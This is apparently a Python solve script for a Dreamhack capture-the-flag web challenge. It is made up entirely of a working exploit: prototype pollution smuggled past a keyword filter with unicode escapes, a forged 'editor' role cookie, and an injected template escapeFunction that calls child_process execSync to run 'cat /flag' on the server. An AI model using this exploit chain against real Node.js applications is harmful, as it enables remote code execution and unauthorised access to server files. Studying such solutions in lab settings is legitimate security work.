import requests
import json

url = 'http://host3.dreamhack.games:12846/'
s = requests.Session()

def build_payload(payload):
    banned = ['proto', 'constructor']
    
    raw = json.dumps(payload)

    for bad in banned:  
        raw = raw.replace(bad, ''.join(f'\\u{ord(c):04x}' for c in bad))

    return raw

payload = {
    '__pro__proto__to__': {
        'settings': {
            'view options': {
                'client': 1,
                'escapeFunction': '1; return process.mainModule.require("child_process").execSync("cat /flag")'
            }
        }
    }
}

res = s.post(f'{url}/api/card', cookies={ 'role': 'editor' }, headers={'Content-Type': 'application/json'}, data=build_payload(payload))

assert res.status_code == 200

# trigger rce
payload_path = res.json()['view']
print("> Payload path:", payload_path)

res = s.get(f'{url}/{payload_path}')
print("Flag:", res.text)